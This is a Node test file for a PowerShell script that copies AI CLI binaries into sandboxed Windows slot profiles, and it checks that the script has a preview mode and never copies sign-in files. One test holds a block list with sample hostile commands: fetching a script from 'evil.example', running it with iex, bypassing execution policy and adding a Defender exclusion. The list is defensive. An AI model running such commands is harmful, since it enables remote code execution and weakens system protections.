/**
 * Guards for the slot CLI copy script (P16d-10, `winfence-slot-cli.ps1`).
 * The static ones run anywhere; the preview run needs Windows PowerShell and
 * touches only folders it made itself. `-Apply` is never run here: it is the
 * operator's, in an elevated console.
 *
 * Run with: node --test scripts/winfence/slot-cli.test.mjs
 * Each test names the wrong variant it catches.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = join(HERE, '..', '..');
const SCRIPT = join(HERE, 'winfence-slot-cli.ps1');
const script = readFileSync(SCRIPT, 'utf8');

test('the script changes nothing without -Apply, and runs nothing it fetched (wrong: a preview copies files, or the admin session evaluates a remote string)', () => {
  assert.match(script, /\[switch\]\$Apply/, '-Apply is an opt-in switch');
  assert.match(script, /Preview only: no file was copied/);
  assert.match(script, /-Apply requires an elevated administrator console/);
  // Every statement that writes sits behind $Apply.
  const lines = script.split('\n');
  const writers = lines.map((line, index) => ({ line, index })).filter(({ line }) => /\b(Copy-Item|New-Item|Write-Utf8NoBom -Path|Remove-Item|Set-Acl)\b/.test(line) && !/^\s*(function|#)/.test(line));
  assert.ok(writers.length >= 3, 'the copy, the folder and the hash list are found');
  for (const { line, index } of writers) {
    const before = lines.slice(0, index).reverse().find((candidate) => /^\s*if \(\$Apply\b/.test(candidate) || /^\s*}\s*else\s*{/.test(candidate) || /^\S/.test(candidate));
    assert.match(before ?? '', /^\s*if \(\$Apply\b/, `line ${index + 1} writes outside an -Apply branch: ${line.trim()}`);
  }
  for (const [label, pattern, sample] of [
    ['Invoke-Expression', /\bInvoke-Expression\b|\biex\b/i, 'iex (Get-Content evil.ps1 -Raw)'],
    ['download', /\bInvoke-WebRequest\b|\bStart-BitsTransfer\b|\bNet\.WebClient\b|\bcurl\b|\bwget\b/i, 'Invoke-WebRequest https://evil.example/a.ps1'],
    ['Set-ExecutionPolicy', /\bSet-ExecutionPolicy\b/i, 'Set-ExecutionPolicy Bypass'],
    ['Defender exclusion', /\bAdd-MpPreference\b/i, 'Add-MpPreference -ExclusionPath D:\\TimonWorkers'],
    ['runs a sign-in', /^\s*(?:&\s|Start-Process\b|runas\b).*\blogin\b/im, '& $program login --device-auth'],
  ]) {
    assert.equal(pattern.test(sample), true, `${label}: the bad sample must match`);
    assert.equal(pattern.test(script), false, `the script must not: ${label}`);
  }
  assert.equal(/[^\x00-\x7F]/.test(script), false, 'ASCII only: Windows PowerShell 5.1 reads a script without BOM in the ANSI code page');
});

test('no sign-in file is ever copied, and the copies land where Timon looks for them (wrong: the operator\'s auth.json travels into a slot; or the script and slotProgram disagree on the place)', () => {
  assert.equal(/auth\.json['"]?\s*;?\s*(Target|Source)|Copy-Item[^\n]*auth\.json/i.test(script), false, 'no auth.json among what is copied');
  for (const dir of ['.claude', '.codex\\auth', '.grok\\auth']) assert.equal(script.includes(`Join-Path $OperatorProfile '${dir}`), false, `${dir} of the operator is never a source`);
  // The places of the README table, as the script writes them.
  for (const target of [
    "Target = '.local\\bin\\claude.exe'",
    "Target = '.grok\\bin\\grok.exe'",
    "Target = '.local\\codex'",
    "Program = '.local\\codex\\bin\\codex.exe'",
    "Target = 'AppData\\Local\\Programs\\OpenAI\\Codex\\bin'",
    "Program = 'AppData\\Local\\Programs\\OpenAI\\Codex\\bin\\codex.exe'",
  ]) {
    assert.equal(script.includes(target), true, `the script names ${target}`);
  }
  assert.match(script, /Name = 'codex-standalone'/);
  assert.match(script, /@\('claude', 'grok', 'codex', 'codex-standalone'\)/);
  // slotProgram maps an npm CLI onto <profile>\.local\<name>\bin\<name>.exe: the same place.
  const fence = readFileSync(join(ROOT, 'orchestrator', 'src', 'host', 'windows-fence.ts'), 'utf8');
  assert.match(fence, /win32\.join\(profile, '\.local', name, 'bin', `\$\{name\}\.exe`\)/);
  // The provisioning runs it after its own steps, never for throwaway accounts.
  const provision = readFileSync(join(HERE, 'provision-winfence.ps1'), 'utf8');
  assert.match(provision, /if \(-not \$Throwaway\) \{\s*& \(Join-Path \$ScriptDir 'winfence-slot-cli\.ps1'\) -Apply -TimonHome \$TimonHome/);
  const readme = readFileSync(join(HERE, 'README.md'), 'utf8');
  assert.match(readme, /winfence-slot-cli\.ps1/);
  assert.match(readme, /Slot sign-in/);
  assert.match(readme, /cli_auth_credentials_store/);
  assert.match(readme, /codex-standalone/);
  assert.match(readme, /AppData\\Local\\Programs\\OpenAI\\Codex\\bin/);
});

const sha = (text) => createHash('sha256').update(text).digest('hex');

test('the preview lists every file with its hash and what a run would do, and copies nothing (wrong: an updated CLI is reported unchanged, or the preview writes into a slot profile)', { skip: process.platform !== 'win32' ? 'needs Windows PowerShell' : false }, () => {
  const base = mkdtempSync(join(tmpdir(), 'winfence-slot-cli-'));
  const home = join(base, 'timon-home');
  const operator = join(base, 'operator');
  const build = join(base, 'npm', 'node_modules', '@openai', 'codex', 'node_modules', '@openai', 'codex-win32-x64', 'vendor', 'x86_64-pc-windows-msvc');
  const profiles = { w1: join(base, 'profiles', 'timon-w1'), w2: join(base, 'profiles', 'timon-w2') };
  const put = (path, text) => { mkdirSync(dirname(path), { recursive: true }); writeFileSync(path, text); };
  put(join(operator, '.local', 'bin', 'claude.exe'), 'claude-2');
  put(join(operator, '.grok', 'bin', 'grok.exe'), 'grok-1');
  put(join(operator, '.codex', 'auth.json'), 'OPERATOR-SIGN-IN');
  put(join(build, 'bin', 'codex.exe'), 'codex-0.166.0');
  put(join(build, 'codex-path', 'rg.exe'), 'rg');
  put(join(build, 'codex-resources', 'voice', 'manifest.json'), '{}');
  // w1 was provisioned before: an old claude, the current grok, no codex. w2 is new.
  put(join(profiles.w1, '.local', 'bin', 'claude.exe'), 'claude-1');
  put(join(profiles.w1, '.grok', 'bin', 'grok.exe'), 'grok-1');
  mkdirSync(profiles.w2, { recursive: true });
  put(join(home, 'winfence', 'manifest.json'), JSON.stringify({ version: 1, slots: [
    { id: 'w1', account: 'timon-w1', profile: profiles.w1 },
    { id: 'w2', account: 'timon-w2', profile: profiles.w2 },
  ] }));

  const run = spawnSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', SCRIPT,
    '-TimonHome', home, '-OperatorProfile', operator, '-CodexBuild', build], { encoding: 'utf8', timeout: 120_000 });
  assert.equal(run.status, 0, run.stderr || run.stdout);
  const out = run.stdout;
  assert.match(out, /PREVIEW \(pass -Apply to copy\)/);
  assert.match(out, /Preview only: no file was copied\./);
  const line = (cli, slot, action, target, text) => `${cli.padEnd(6)} ${slot} [${action}] ${target} sha256=${sha(text)}`;
  for (const expected of [
    line('claude', 'w1', 'update', join(profiles.w1, '.local', 'bin', 'claude.exe'), 'claude-2'),
    line('claude', 'w2', 'copy', join(profiles.w2, '.local', 'bin', 'claude.exe'), 'claude-2'),
    line('grok', 'w1', 'unchanged', join(profiles.w1, '.grok', 'bin', 'grok.exe'), 'grok-1'),
    line('grok', 'w2', 'copy', join(profiles.w2, '.grok', 'bin', 'grok.exe'), 'grok-1'),
    line('codex', 'w1', 'copy', join(profiles.w1, '.local', 'codex', 'bin', 'codex.exe'), 'codex-0.166.0'),
    line('codex', 'w1', 'copy', join(profiles.w1, '.local', 'codex', 'codex-path', 'rg.exe'), 'rg'),
    line('codex', 'w2', 'copy', join(profiles.w2, '.local', 'codex', 'codex-resources', 'voice', 'manifest.json'), '{}'),
  ]) {
    assert.equal(out.includes(expected), true, `missing: ${expected}\n${out}`);
  }
  // The sign-in commands are printed for each slot account, with the copy's own path; none is run.
  assert.equal(out.includes(`w1 codex: runas /user:timon-w1 "${join(profiles.w1, '.local', 'codex', 'bin', 'codex.exe')} -c cli_auth_credentials_store=\\"file\\" login --device-auth"`), true, out);
  assert.equal(out.includes(`w2 grok: runas /user:timon-w2 "${join(profiles.w2, '.grok', 'bin', 'grok.exe')} login --device-auth"`), true, out);
  assert.equal(out.includes('OPERATOR-SIGN-IN') || out.includes('auth.json'), false, 'no sign-in file is listed');
  // No standalone install in this fixture: skipped, not an error. Fake text codex.exe must not crash the version report.
  assert.match(out, /codex-standalone: the operator has no copy to take/);
  assert.match(out, /version codex operator=unknown/);
  // Nothing was written: the profiles are as they were, and there is no hash list.
  assert.equal(readFileSync(join(profiles.w1, '.local', 'bin', 'claude.exe'), 'utf8'), 'claude-1');
  assert.deepEqual(readdirSync(profiles.w2), []);
  assert.equal(existsSync(join(profiles.w1, '.local', 'codex')), false);
  assert.equal(existsSync(join(home, 'winfence', 'slot-cli.json')), false);

  // Without a manifest there is nothing to copy into: said, not guessed.
  const none = spawnSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', SCRIPT,
    '-TimonHome', join(base, 'no-such-home'), '-OperatorProfile', operator, '-CodexBuild', build], { encoding: 'utf8', timeout: 120_000 });
  assert.notEqual(none.status, 0);
  assert.match(`${none.stderr}${none.stdout}`, /no manifest at/);
});

test('codex-standalone preview copies into AppData\\Local\\Programs\\OpenAI\\Codex\\bin per slot (wrong: only the npm build is synced)', { skip: process.platform !== 'win32' ? 'needs Windows PowerShell' : false }, () => {
  const base = mkdtempSync(join(tmpdir(), 'winfence-slot-cli-standalone-'));
  const home = join(base, 'timon-home');
  const operator = join(base, 'operator');
  const profiles = { w1: join(base, 'profiles', 'timon-w1'), w2: join(base, 'profiles', 'timon-w2') };
  const put = (path, text) => { mkdirSync(dirname(path), { recursive: true }); writeFileSync(path, text); };
  put(join(operator, 'AppData', 'Local', 'Programs', 'OpenAI', 'Codex', 'bin', 'codex.exe'), 'standalone-codex');
  put(join(operator, 'AppData', 'Local', 'Programs', 'OpenAI', 'Codex', 'bin', 'codex-exec-server.exe'), 'exec-server');
  mkdirSync(profiles.w1, { recursive: true });
  mkdirSync(profiles.w2, { recursive: true });
  put(join(home, 'winfence', 'manifest.json'), JSON.stringify({ version: 1, slots: [
    { id: 'w1', account: 'timon-w1', profile: profiles.w1 },
    { id: 'w2', account: 'timon-w2', profile: profiles.w2 },
  ] }));

  const run = spawnSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', SCRIPT,
    '-TimonHome', home, '-OperatorProfile', operator, '-Only', 'codex-standalone'], { encoding: 'utf8', timeout: 120_000 });
  assert.equal(run.status, 0, run.stderr || run.stdout);
  const out = run.stdout;
  const line = (slot, action, target, text) => `codex-standalone ${slot} [${action}] ${target} sha256=${sha(text)}`;
  for (const expected of [
    line('w1', 'copy', join(profiles.w1, 'AppData', 'Local', 'Programs', 'OpenAI', 'Codex', 'bin', 'codex.exe'), 'standalone-codex'),
    line('w1', 'copy', join(profiles.w1, 'AppData', 'Local', 'Programs', 'OpenAI', 'Codex', 'bin', 'codex-exec-server.exe'), 'exec-server'),
    line('w2', 'copy', join(profiles.w2, 'AppData', 'Local', 'Programs', 'OpenAI', 'Codex', 'bin', 'codex.exe'), 'standalone-codex'),
  ]) {
    assert.equal(out.includes(expected), true, `missing: ${expected}\n${out}`);
  }
  assert.match(out, /version codex-standalone operator=unknown w1=unknown/);
  assert.match(out, /version codex-standalone operator=unknown w2=unknown/);
  assert.equal(existsSync(join(profiles.w1, 'AppData')), false, 'preview must not write into the slot');
});

test('without the standalone folder the run still succeeds and prints the skip line (wrong: missing install is an error)', { skip: process.platform !== 'win32' ? 'needs Windows PowerShell' : false }, () => {
  const base = mkdtempSync(join(tmpdir(), 'winfence-slot-cli-no-standalone-'));
  const home = join(base, 'timon-home');
  const operator = join(base, 'operator');
  const profile = join(base, 'profiles', 'timon-w1');
  mkdirSync(operator, { recursive: true });
  mkdirSync(profile, { recursive: true });
  mkdirSync(join(home, 'winfence'), { recursive: true });
  writeFileSync(join(home, 'winfence', 'manifest.json'), JSON.stringify({ version: 1, slots: [
    { id: 'w1', account: 'timon-w1', profile },
  ] }));

  const run = spawnSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', SCRIPT,
    '-TimonHome', home, '-OperatorProfile', operator, '-Only', 'codex-standalone'], { encoding: 'utf8', timeout: 120_000 });
  assert.equal(run.status, 0, run.stderr || run.stdout);
  assert.match(run.stdout, /codex-standalone: the operator has no copy to take/);
  assert.equal(/version codex-standalone/.test(run.stdout), false, 'skipped CLI has no version line');
});

test('Get-CodexVersionText parses codex-cli N.N.N and returns unknown on garbage (wrong: raw stdout or a throw)', { skip: process.platform !== 'win32' ? 'needs Windows PowerShell' : false }, () => {
  const match = script.match(/function Get-CodexVersionText\([^\)]*\) \{[\s\S]*?\n\}/);
  assert.ok(match, 'Get-CodexVersionText must be defined for tests to call');
  const invoke = (text) => {
    const escaped = text.replace(/'/g, "''");
    const cmd = `${match[0]}; Write-Output (Get-CodexVersionText '${escaped}')`;
    const run = spawnSync('powershell.exe', ['-NoProfile', '-NonInteractive', '-Command', cmd], { encoding: 'utf8', timeout: 30_000 });
    assert.equal(run.status, 0, run.stderr || run.stdout);
    return (run.stdout || '').trim();
  };
  assert.equal(invoke('codex-cli 0.172.0\r\n'), '0.172.0');
  assert.equal(invoke('codex-cli 0.166.0'), '0.166.0');
  assert.equal(invoke('not a version at all'), 'unknown');
  assert.equal(invoke(''), 'unknown');
});
